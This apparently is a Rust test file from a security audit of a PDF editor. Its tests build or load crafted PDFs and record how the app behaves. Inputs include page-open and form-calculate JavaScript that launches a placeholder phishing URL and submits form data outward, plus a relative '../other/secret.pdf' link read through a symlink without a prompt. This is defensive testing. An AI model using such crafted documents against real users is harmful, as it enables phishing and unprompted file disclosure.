//! Runtime checks for the untrusted-PDF audit. Exercises the same session and app methods the
//! desktop shell uses. Not a product feature.

use std::path::PathBuf;
use std::sync::Arc;

use pdfcraft_engine::{Edit, FieldValue, Session};

use crate::PdfCraftApp;

fn repro(name: &str) -> Vec<u8> {
    let path = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../docs/security/repro").join(name);
    std::fs::read(&path).unwrap_or_else(|e| panic!("read {}: {e}", path.display()))
}

fn pdf_of(objs: &[String]) -> Vec<u8> {
    let mut out = b"%PDF-1.7\n".to_vec();
    let mut offsets = Vec::new();
    for (i, object) in objs.iter().enumerate() {
        offsets.push(out.len());
        out.extend_from_slice(format!("{} 0 obj\n{object}\nendobj\n", i + 1).as_bytes());
    }
    let xref = out.len();
    out.extend_from_slice(format!("xref\n0 {}\n0000000000 65535 f \n", objs.len() + 1).as_bytes());
    for offset in offsets {
        out.extend_from_slice(format!("{offset:010} 00000 n \n").as_bytes());
    }
    out.extend_from_slice(format!("trailer\n<< /Size {} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n", objs.len() + 1).as_bytes());
    out
}

fn requests(output: &pdfcraft_engine::js::JsOutput) -> Vec<String> {
    output.requests.iter().map(|request| format!("{request:?}")).collect()
}

fn field_value(session: &Session, id: pdfcraft_engine::DocId, name: &str) -> Vec<String> {
    session.get(id).unwrap().form.iter().find(|field| field.name == name).unwrap().value.clone()
}

fn fresh() -> (PdfCraftApp, egui::Context) {
    (PdfCraftApp::for_unit_tests(), egui::Context::default())
}

/// Page-open JavaScript asks for a URL; the catalog open action's URL and print requests do not.
#[test]
fn page_open_emits_launch_url_and_catalog_open_does_not() {
    let bytes = repro("page-open-launchurl.pdf");
    let mut session = Session::new();
    let id = session.open("page-open-launchurl.pdf", None, Arc::new(bytes), None).unwrap();
    let on_open = session.take_js_output(id);
    println!("AUDIT JS-002 catalog-on-open requests={:?}", requests(&on_open));
    assert!(on_open.requests.is_empty(), "opening the file does not itself run the page action: {on_open:?}");
    let shown = session.show_page(id, 0, 0.0);
    let kinds = requests(&shown.output);
    println!("AUDIT JS-002 show_page requests={kinds:?} errors={:?}", shown.output.errors);
    assert!(kinds.iter().any(|kind| kind.contains("LaunchUrl") && kind.contains("https://example.invalid/phish")), "{kinds:?}");

    let mut session = Session::new();
    let id = session.open("catalog-openaction-url-print.pdf", None, Arc::new(repro("catalog-openaction-url-print.pdf")), None).unwrap();
    let opened = session.take_js_output(id);
    println!("AUDIT JS-002 catalog OpenAction requests={:?} errors={:?}", requests(&opened), opened.errors);
    assert!(opened.requests.iter().all(|request| !matches!(request, pdfcraft_engine::js::Request::LaunchUrl(_) | pdfcraft_engine::js::Request::Print)), "{opened:?}");

    let (mut app, ctx) = fresh();
    app.open_bytes(&ctx, "page-open-launchurl.pdf", None, repro("page-open-launchurl.pdf")).unwrap();
    app.script_tick(&ctx);
    let pending = app.pending_link.as_ref().map(|link| link.url.clone());
    println!("AUDIT JS-002 ui pending_link={pending:?}");
    assert_eq!(pending.as_deref(), Some("https://example.invalid/phish"));
}

/// A relative GoToR is queued for open without the absolute-path prompt, and the reader follows a symlink.
#[test]
fn relative_gotor_queues_open_without_prompt_and_follows_symlink() {
    let root = std::env::temp_dir().join(format!("pdfcraft-audit-gotor-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    let inbox = root.join("inbox");
    let other = root.join("other");
    std::fs::create_dir_all(&inbox).unwrap();
    std::fs::create_dir_all(&other).unwrap();
    let marker = b"%PDF-1.7\n% audit-secret-marker\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n";
    std::fs::write(other.join("secret.pdf"), marker).unwrap();
    let source = inbox.join("gotor-parent.pdf");
    std::fs::write(&source, repro("gotor-parent.pdf")).unwrap();
    std::os::unix::fs::symlink(other.join("secret.pdf"), inbox.join("alias.pdf")).unwrap();

    let spec = "../other/secret.pdf";
    let resolved = pdfcraft_engine::resolve_remote_document_path(Some(source.as_path()), spec).unwrap();
    let absolute = pdfcraft_engine::remote_document_path_is_absolute(spec);
    let read = pdfcraft_engine::read_remote_document(&resolved).unwrap();
    let via_link = pdfcraft_engine::read_remote_document(&inbox.join("alias.pdf")).unwrap();
    let marker = b"audit-secret-marker";
    println!("AUDIT PATH-003 absolute={absolute} resolved={} read_has_marker={} symlink_has_marker={}", resolved.display(), read.windows(marker.len()).any(|window| window == marker), via_link.windows(marker.len()).any(|window| window == marker));
    assert!(!absolute);
    assert!(read.windows(marker.len()).any(|window| window == marker));
    assert!(via_link.windows(marker.len()).any(|window| window == marker));

    let (mut app, ctx) = fresh();
    app.open_bytes(&ctx, "gotor-parent.pdf", Some(source.display().to_string()), repro("gotor-parent.pdf")).unwrap();
    let id = app.views[0].id;
    let before = app.pending_opens.len();
    app.open_remote_link(id, spec.to_string(), pdfcraft_render::RemoteDestination::Default);
    println!("AUDIT PATH-003 relative prompt={:?} queued={}", app.pending_remote_link.as_ref().map(|pending| pending.path.display().to_string()), app.pending_opens.len() - before);
    assert!(app.pending_remote_link.is_none(), "a relative target is not held for consent");
    assert!(app.pending_opens.len() > before, "the open is queued immediately");
    assert!(app.pending_opens.last().unwrap().path.as_deref().is_some_and(|path| path.ends_with("secret.pdf")));

    let (mut app, ctx) = fresh();
    app.open_bytes(&ctx, "gotor-parent.pdf", Some(source.display().to_string()), repro("gotor-parent.pdf")).unwrap();
    let id = app.views[0].id;
    let absolute_target = other.join("secret.pdf");
    app.open_remote_link(id, absolute_target.display().to_string(), pdfcraft_render::RemoteDestination::Default);
    println!("AUDIT PATH-003 absolute prompt={:?}", app.pending_remote_link.as_ref().map(|pending| pending.path.display().to_string()));
    assert!(app.pending_remote_link.is_some(), "an absolute target waits");
    assert!(app.pending_opens.is_empty(), "nothing is read until the prompt is accepted");
    let _ = std::fs::remove_dir_all(&root);
}

/// Viewer preferences hide the chrome without raising the full-screen prompt.
#[test]
fn hide_chrome_applies_without_full_screen_prompt() {
    let (mut app, ctx) = fresh();
    app.open_bytes(&ctx, "hide-chrome-launch-pdf.pdf", None, repro("hide-chrome-launch-pdf.pdf")).unwrap();
    let hidden = app.hidden_interface();
    let full_screen = app.prompts.full_screen.is_some();
    println!("AUDIT UI-004 hidden=({} {} {}) full_screen_prompt={full_screen}", hidden.toolbar, hidden.menubar, hidden.window_ui);
    assert!(hidden.toolbar && hidden.menubar && hidden.window_ui);
    assert!(!full_screen);
    assert!(!app.full_screen());
}

/// A portfolio's `/D` PDF is opened into its own tab by the frame hook, without another click.
#[test]
fn portfolio_initial_pdf_opens_on_present() {
    let inner = b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n";
    let portfolio = portfolio_pdf("/Collection << /D (form.pdf) /View /T >>", &[("intro.txt", b"hello"), ("form.pdf", inner)]);
    let mut session = Session::new();
    let id = session.open("portfolio.pdf", None, Arc::new(portfolio.clone()), None).unwrap();
    let info = session.get(id).unwrap().info.portfolio.clone();
    println!("AUDIT EMB-005 engine portfolio={info:?}");
    assert!(info.as_ref().is_some_and(|portfolio| portfolio.initial == Some(1)));

    let (mut app, ctx) = fresh();
    app.open_bytes(&ctx, "portfolio.pdf", None, portfolio).unwrap();
    assert_eq!(app.views.len(), 1, "only the cover is open before the frame hook");
    app.present_portfolios(&ctx);
    let names: Vec<_> = app.views.iter().filter_map(|view| app.session.get(view.id).map(|doc| doc.name.clone())).collect();
    println!("AUDIT EMB-005 tabs={names:?}");
    assert_eq!(names.len(), 2);
    assert!(names.iter().any(|name| name.contains("form.pdf")));
}

fn portfolio_pdf(catalog: &str, files: &[(&str, &[u8])]) -> Vec<u8> {
    let names: String = files.iter().enumerate().map(|(index, (name, _))| format!("({name}) {} 0 R ", 5 + 2 * index)).collect();
    let mut objects = vec![
        format!("<< /Type /Catalog /Pages 2 0 R {catalog} /Names << /EmbeddedFiles << /Names [{names}] >> >> >>"),
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>".into(),
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>".into(),
    ];
    for (index, (name, data)) in files.iter().enumerate() {
        objects.push(format!("<< /Type /EmbeddedFile /Length {} >>\nstream\n{}\nendstream", data.len(), String::from_utf8_lossy(data)));
        objects.push(format!("<< /Type /Filespec /F ({name}) /UF ({name}) /EF << /F {} 0 R >> >>", 4 + 2 * index));
    }
    pdf_of(&objects)
}

/// The QR scanner dialog is not part of the built app, and the menu command does not open a URL.
#[test]
fn qr_scanner_is_not_wired_and_command_opens_nothing() {
    let (mut app, ctx) = fresh();
    let ran = app.execute(&ctx, "file.qr_scanner");
    println!("AUDIT QR-001 execute file.qr_scanner={ran} pending_link={:?} pending_urls={}", app.pending_link.is_some(), app.pending_urls.len());
    assert!(!ran, "the command is registered but has no handler, so it does not open the scanner");
    assert!(app.pending_link.is_none());
    assert!(app.pending_urls.is_empty());
    let scanner_is_module = std::fs::read_to_string(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src/dialogs.rs")).unwrap().contains("qr_scanner_ui");
    let hover_is_module = std::fs::read_to_string(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("src/canvas.rs")).unwrap().contains("qr_hover");
    println!("AUDIT QR-001 dialogs.rs mentions scanner={scanner_is_module} canvas.rs mentions hover={hover_is_module}");
    assert!(!scanner_is_module && !hover_is_module, "neither QR UI file is a module, so its open_url call is not in the binary");
}

/// Typical AcroForm scripts still fill, and a calculate script's outward requests are still emitted.
#[test]
fn acroform_field_scripts_run_and_calculate_can_ask_for_a_url() {
    let form = form_pdf();
    let mut session = Session::new().with_clock(|| 1_700_000_000);
    let id = session.open("form.pdf", None, Arc::new(form.clone()), None).unwrap();
    session.apply(id, Edit::SetFieldValue { name: "amount".into(), value: FieldValue::Text("10".into()) }).unwrap();
    session.apply(id, Edit::SetFieldValue { name: "extra".into(), value: FieldValue::Text("2.5".into()) }).unwrap();
    let total = field_value(&session, id, "total");
    let doubled = field_value(&session, id, "doubled");
    println!("AUDIT FORM sum total={total:?} doubled={doubled:?}");
    assert_eq!(total, ["12.5"]);
    assert_eq!(doubled, ["25"], "CO runs total before doubled, so the double sees the new sum");

    session.apply(id, Edit::SetFieldValue { name: "qty".into(), value: FieldValue::Text("$1,234.50".into()) }).unwrap();
    let qty = field_value(&session, id, "qty");
    let saved = session.save_bytes(id).unwrap();
    let shown = decoded_streams_contain(&saved, b"1,234.50");
    println!("AUDIT FORM qty stored={qty:?} appearance_has_grouped_decimals={shown}");
    assert!(qty.first().is_some_and(|value| value.starts_with("1234.5")), "{qty:?}");
    assert!(shown, "AFNumber_Format writes the grouped display into the field appearance");

    let rejected = session.apply(id, Edit::SetFieldValue { name: "qty".into(), value: FieldValue::Text("-3".into()) });
    println!("AUDIT FORM negative qty={rejected:?}");
    assert!(rejected.is_err(), "validate refuses a negative number");

    session.apply(id, Edit::SetFieldValue { name: "when".into(), value: FieldValue::Text("11/30/2026".into()) }).unwrap();
    let when = field_value(&session, id, "when");
    println!("AUDIT FORM date stored={when:?}");
    assert!(when.iter().any(|value| value.contains("2026")), "{when:?}");
    let bad_date = session.apply(id, Edit::SetFieldValue { name: "when".into(), value: FieldValue::Text("13/40/2026".into()) });
    println!("AUDIT FORM bad date={bad_date:?}");
    assert!(bad_date.is_err(), "the date keystroke refuses a date the pattern cannot read");

    let outward = session.take_js_output(id);
    println!("AUDIT FORM calculate outward requests={:?}", requests(&outward));
    assert!(outward.requests.iter().any(|request| matches!(request, pdfcraft_engine::js::Request::LaunchUrl(_))), "a calculate script's launchURL is kept: {outward:?}");
    assert!(outward.requests.iter().any(|request| matches!(request, pdfcraft_engine::js::Request::Submit(_))), "submitForm is kept: {outward:?}");
    assert!(outward.requests.iter().all(|request| !matches!(request, pdfcraft_engine::js::Request::Print)), "mailDoc is a no-op and does not print");

    session.set_javascript(false);
    let id = session.open("form-off.pdf", None, Arc::new(form), None).unwrap();
    session.apply(id, Edit::SetFieldValue { name: "amount".into(), value: FieldValue::Text("10".into()) }).unwrap();
    session.apply(id, Edit::SetFieldValue { name: "extra".into(), value: FieldValue::Text("2.5".into()) }).unwrap();
    let total_off = field_value(&session, id, "total");
    session.apply(id, Edit::SetFieldValue { name: "qty".into(), value: FieldValue::Text("$1,234.50".into()) }).unwrap();
    let qty_off = field_value(&session, id, "qty");
    println!("AUDIT FORM javascript off total={total_off:?} qty={qty_off:?}");
    assert!(total_off.is_empty(), "turning JavaScript off also stops the custom sum");
}

/// The RC4 constructors and the page decode ceiling the running library actually exposes.
#[test]
fn rc4_algorithms_and_page_decode_ceiling_are_the_ones_the_library_uses() {
    use pdfcraft_engine::Algorithm;
    let offered = [Algorithm::Aes256, Algorithm::Aes128, Algorithm::Rc4_128, Algorithm::Rc4_40];
    println!("AUDIT CRYPT-006 algorithms={offered:?}");
    assert!(matches!(Algorithm::Rc4_40, Algorithm::Rc4_40));
    assert_ne!(format!("{:?}", Algorithm::Rc4_40), format!("{:?}", Algorithm::Aes256));
    println!("AUDIT DOS-007 MAX_PAGE_DECODED={}", pdfcraft_cos::MAX_PAGE_DECODED);
    assert_eq!(pdfcraft_cos::MAX_PAGE_DECODED, 256 << 20);
}

fn form_pdf() -> Vec<u8> {
    let text = |name: &str, y: i32, extra: &str| format!("<< /Type /Annot /Subtype /Widget /FT /Tx /T ({name}) /Rect [20 {y} 180 {}] /P 3 0 R /F 4 {extra} >>", y + 18);
    let sum = "event.value = Number(getField('amount').value) + Number(getField('extra').value); app.launchURL('https://example.invalid/from-calc'); this.submitForm('https://example.invalid/submit'); this.mailDoc(true);";
    let double = "event.value = Number(getField('total').value) * 2;";
    pdf_of(&[
        "<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [4 0 R 5 0 R 6 0 R 7 0 R 8 0 R 9 0 R] /CO [6 0 R 7 0 R] /DA (/Helv 0 Tf 0 g) /DR << /Font << /Helv 10 0 R >> >> >> >>".into(),
        "<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 300 400] >>".into(),
        "<< /Type /Page /Parent 2 0 R /Annots [4 0 R 5 0 R 6 0 R 7 0 R 8 0 R 9 0 R] >>".into(),
        text("amount", 340, ""),
        text("extra", 310, ""),
        text("total", 280, &format!("/AA << /C << /S /JavaScript /JS ({}) >> >>", escape_pdf(sum))),
        text("doubled", 250, &format!("/AA << /C << /S /JavaScript /JS ({}) >> >>", escape_pdf(double))),
        text(
            "qty",
            220,
            "/AA << /K << /S /JavaScript /JS (AFNumber_Keystroke\\(2, 0, 0, 0, \"\\044\", true\\);) >> /F << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, \"\\044\", true\\);) >> /V << /S /JavaScript /JS (if \\(event.value < 0\\) event.rc = false;) >> >>",
        ),
        text(
            "when",
            190,
            "/AA << /K << /S /JavaScript /JS (AFDate_KeystrokeEx\\(\"mm/dd/yyyy\"\\);) >> /F << /S /JavaScript /JS (AFDate_FormatEx\\(\"mm/dd/yyyy\"\\);) >> >>",
        ),
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>".into(),
    ])
}

fn escape_pdf(source: &str) -> String {
    source.replace('\\', "\\\\").replace('(', "\\(").replace(')', "\\)")
}

/// Whether any decoded stream of `bytes` contains `needle`. Appearances are stored compressed.
fn decoded_streams_contain(bytes: &Arc<Vec<u8>>, needle: &[u8]) -> bool {
    let Ok(doc) = pdfcraft_cos::Document::open(Arc::clone(bytes)) else { return false };
    doc.object_numbers().into_iter().any(|number| {
        doc.try_get(number).ok().is_some_and(|object| match &*object {
            pdfcraft_cos::Object::Stream(stream) => stream.decoded().ok().is_some_and(|data| data.windows(needle.len()).any(|window| window == needle)),
            _ => false,
        })
    })
}
